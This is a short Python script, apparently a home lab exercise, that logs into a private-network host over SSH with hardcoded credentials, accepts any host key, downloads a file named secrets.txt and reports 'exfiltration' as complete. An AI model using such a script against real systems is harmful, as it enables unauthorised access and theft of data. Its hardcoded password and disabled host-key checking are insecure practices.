import paramiko

host = "192.168.100.10"
utente = "labtest"
password = "Summer2026"

client = paramiko.SSHClient()
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
client.connect(hostname=host, username=utente, password=password, timeout=5,
                look_for_keys=False, allow_agent=False)

sftp = client.open_sftp()
sftp.get("/home/labtest/documenti/secrets.txt", "~/pythonlab/secrets_esfiltrato.txt")
sftp.close()
client.close()

print("Exfiltration completata: file copiato sul Mac.")

